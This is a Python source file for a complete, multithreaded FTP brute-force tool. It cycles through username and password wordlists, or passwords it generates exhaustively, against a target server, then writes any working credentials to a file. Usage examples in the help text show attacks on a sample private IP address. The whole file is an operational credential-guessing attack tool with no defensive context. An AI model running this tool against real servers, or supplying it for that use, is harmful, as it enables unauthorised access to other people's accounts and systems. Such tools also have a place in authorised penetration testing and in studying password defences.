import ftplib
from threading import Thread, Lock
import queue
from colorama import init, Fore
import sys 
import argparse
import itertools
import string
import time
import signal
from datetime import datetime
import os

init()

GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
BLUE = Fore.BLUE
YELLOW = Fore.YELLOW
CYAN = Fore.CYAN

# Global variables
q = queue.Queue()
found_credentials = False
credentials_lock = Lock()
stats_lock = Lock()
stats = {
    'attempted': 0,
    'successful': 0,
    'failed': 0,
    'start_time': None
}

def save_credentials(hostname, username, password, port, output_file="credentials.txt"):
    """Save found credentials atomically."""
    global found_credentials
    with credentials_lock:
        if found_credentials:
            return  # Already found by another thread
        
        found_credentials = True
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(output_file, 'w') as f:
                f.write(f"# FTP Credentials Found\n")
                f.write(f"# Timestamp: {timestamp}\n")
                f.write(f"# Hostname: {hostname}\n")
                f.write(f"# Port: {port}\n")
                f.write(f"# Username: {username}\n")
                f.write(f"# Password: {password}\n\n")
                f.write(f"ftp://{username}:{password}@{hostname}:{port}\n")
            print(f"{GREEN}[+] Credentials saved to {output_file}{RESET}")
        except Exception as e:
            print(f"{RED}[!] Error saving credentials: {str(e)}{RESET}")

def connect_ftp(host, port, timeout, delay, output_file):
    """Worker thread for FTP brute forcing."""
    global found_credentials
    
    while True:
        try:
            # Use timeout to avoid blocking forever
            try:
                user, password = q.get(timeout=1)
            except queue.Empty:
                if found_credentials:
                    break
                continue
            
            if found_credentials:
                q.task_done()
                break
            
            # Rate limiting
            if delay > 0:
                time.sleep(delay)
            
            with stats_lock:
                stats['attempted'] += 1
                current_attempt = stats['attempted']
            
            # Try FTP connection
            server = None
            try:
                server = ftplib.FTP()
                server.connect(host, port, timeout=timeout)
                server.login(user, password)
                
                # Success!
                with stats_lock:
                    stats['successful'] += 1
                
                print(f"{GREEN}[+] SUCCESS! Found valid credentials:{RESET}")
                print(f"{GREEN}    Hostname: {host}:{port}{RESET}")
                print(f"{GREEN}    Username: {user}{RESET}")
                print(f"{GREEN}    Password: {password}{RESET}")
                
                save_credentials(host, user, password, port, output_file)
                
                # Signal other threads to stop
                found_credentials = True
                # Clear remaining queue items
                while not q.empty():
                    try:
                        q.get_nowait()
                        q.task_done()
                    except queue.Empty:
                        break
                
                server.quit()
                q.task_done()
                break
                
            except ftplib.error_perm:
                # Authentication failed
                with stats_lock:
                    stats['failed'] += 1
                # Only print every 10th attempt to reduce spam
                if stats['attempted'] % 10 == 0:
                    print(f"{YELLOW}[*] Attempt {current_attempt}: Trying {user}:{password}{RESET}")
            except ftplib.error_temp as e:
                # Temporary error - might want to retry
                with stats_lock:
                    stats['failed'] += 1
            except Exception as e:
                with stats_lock:
                    stats['failed'] += 1
                # Don't print every error to avoid spam
                if "timed out" not in str(e).lower():
                    if stats['attempted'] % 50 == 0:
                        print(f"{RED}[!] Error: {str(e)}{RESET}")
            finally:
                if server:
                    try:
                        server.quit()
                    except:
                        pass
                q.task_done()
            
        except Exception as e:
            print(f"{RED}[!] Worker error: {str(e)}{RESET}")
            q.task_done()

def load_lines(file_path):
    """Load lines from file with error handling."""
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as file:
            lines = [line.strip() for line in file if line.strip()]
        return lines
    except FileNotFoundError:
        print(f"{RED}[!] File not found: {file_path}{RESET}")
        sys.exit(1)
    except Exception as e:
        print(f"{RED}[!] Error reading file {file_path}: {str(e)}{RESET}")
        sys.exit(1)

def generate_passwords(min_length, max_length, chars):
    for length in range(min_length, max_length + 1):
        for password in itertools.product(chars, repeat=length):
            yield ''.join(password)

def print_stats():
    """Print current statistics."""
    with stats_lock:
        elapsed = time.time() - stats['start_time'] if stats['start_time'] else 0
        attempted = stats['attempted']
        successful = stats['successful']
        failed = stats['failed']
        
        if attempted > 0:
            rate = attempted / elapsed if elapsed > 0 else 0
            print(f"\n{CYAN}[*] Statistics:{RESET}")
            print(f"    Attempted: {attempted}")
            print(f"    Successful: {successful}")
            print(f"    Failed: {failed}")
            print(f"    Rate: {rate:.2f} attempts/sec")
            print(f"    Elapsed: {elapsed:.1f} seconds")

def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully."""
    print(f"\n{YELLOW}[!] Interrupted by user{RESET}")
    print_stats()
    sys.exit(0)

def main():
    parser = argparse.ArgumentParser(
        description='Advanced FTP Bruteforce Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Dictionary attack
  %(prog)s --host 192.168.1.100 -u admin -w passwords.txt
  
  # Brute force with wordlists
  %(prog)s --host 192.168.1.100 -U users.txt -w passwords.txt -t 20
  
  # Generate passwords on the fly
  %(prog)s --host 192.168.1.100 -u root -g --min_length 4 --max_length 6
  
  # Custom port and rate limiting
  %(prog)s --host 192.168.1.100 -u admin -w passwords.txt --port 2121 --delay 0.5
        '''
    )
    parser.add_argument('--host', type=str, required=True, help='FTP server host or IP address')
    parser.add_argument('--port', type=int, default=21, help='FTP server port (default: 21)')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Number of threads (default: 10)')
    parser.add_argument('-u', '--user', type=str, help='Single username to use')
    parser.add_argument('-U', '--userlist', type=str, help='File containing username list (one per line)')
    parser.add_argument('-w', '--wordlist', type=str, help='File containing password list (one per line)')
    parser.add_argument('-g', '--generate', action='store_true', help='Generate passwords on the fly')
    parser.add_argument('--min_length', type=int, default=1, help='Minimum password length (default: 1)')
    parser.add_argument('--max_length', type=int, default=4, help='Maximum password length (default: 4)')
    parser.add_argument('-c', '--chars', type=str, default=string.ascii_letters + string.digits,
                       help='Character set for password generation (default: alphanumeric)')
    parser.add_argument('--timeout', type=int, default=5, help='Connection timeout in seconds (default: 5)')
    parser.add_argument('--delay', type=float, default=0, help='Delay between attempts in seconds (default: 0)')
    parser.add_argument('-o', '--output', default='credentials.txt', help='Output file for credentials (default: credentials.txt)')

    args = parser.parse_args()
    
    # Register signal handler
    signal.signal(signal.SIGINT, signal_handler)
    
    host = args.host
    port = args.port
    n_threads = args.threads
    timeout = args.timeout
    delay = args.delay
    output_file = args.output

    # Validate arguments
    if not args.user and not args.userlist:
        print(f"{RED}[!] Error: Please provide a single username (-u) or a userlist file (-U){RESET}")
        sys.exit(1)

    if not args.wordlist and not args.generate:
        print(f"{RED}[!] Error: Please provide a wordlist file (-w) or use --generate{RESET}")
        sys.exit(1)

    # Load users
    if args.userlist:
        users = load_lines(args.userlist)
    else:
        users = [args.user]

    if len(users) == 0:
        print(f"{RED}[!] Error: No valid usernames found{RESET}")
        sys.exit(1)

    # Load or generate passwords
    passwords = []
    total_combinations = 0
    
    if args.wordlist:
        passwords = load_lines(args.wordlist)
        total_combinations = len(users) * len(passwords)
    elif args.generate:
        # Calculate total combinations
        chars_len = len(args.chars)
        for length in range(args.min_length, args.max_length + 1):
            total_combinations += chars_len ** length
        total_combinations *= len(users)
        
        if total_combinations > 1000000:
            print(f"{YELLOW}[!] Warning: {total_combinations:,} combinations will be generated{RESET}")
            response = input("Continue? (y/n): ")
            if response.lower() != 'y':
                sys.exit(0)

    # Print banner
    print(f"{CYAN}{'='*60}{RESET}")
    print(f"{CYAN}  FTP Bruteforce Tool{RESET}")
    print(f"{CYAN}{'='*60}{RESET}")
    print(f"{BLUE}[*] Target: {host}:{port}{RESET}")
    print(f"{BLUE}[*] Usernames: {len(users)}{RESET}")
    
    if args.wordlist:
        print(f"{BLUE}[*] Passwords: {len(passwords)}{RESET}")
        print(f"{BLUE}[*] Total combinations: {total_combinations:,}{RESET}")
    else:
        print(f"{BLUE}[*] Password generation: {args.min_length}-{args.max_length} chars{RESET}")
        print(f"{BLUE}[*] Character set: {len(args.chars)} characters{RESET}")
        print(f"{BLUE}[*] Estimated combinations: {total_combinations:,}{RESET}")
    
    print(f"{BLUE}[*] Threads: {n_threads}{RESET}")
    print(f"{BLUE}[*] Timeout: {timeout}s{RESET}")
    if delay > 0:
        print(f"{BLUE}[*] Delay: {delay}s between attempts{RESET}")
    print(f"{CYAN}{'='*60}{RESET}\n")

    # Populate queue
    stats['start_time'] = time.time()
    
    if args.wordlist:
        for user in users:
            for password in passwords:
                if found_credentials:
                    break
                q.put((user, password))
    else:
        # Generate passwords on the fly
        for user in users:
            if found_credentials:
                break
            for password in generate_passwords(args.min_length, args.max_length, args.chars):
                if found_credentials:
                    break
                q.put((user, password))

    # Start worker threads
    thread_list = []
    for _ in range(n_threads):
        thread = Thread(target=connect_ftp, args=(host, port, timeout, delay, output_file))
        thread.daemon = True
        thread.start()
        thread_list.append(thread)

    # Wait for completion or credential found
    try:
        q.join()
    except KeyboardInterrupt:
        signal_handler(None, None)

    # Wait for threads to finish
    for thread in thread_list:
        thread.join(timeout=1)

    # Print final stats
    print_stats()
    
    if found_credentials:
        print(f"\n{GREEN}[+] Brute force completed successfully!{RESET}")
        sys.exit(0)
    else:
        print(f"\n{RED}[!] No valid credentials found{RESET}")
        sys.exit(1)

if __name__ == '__main__':
    main()
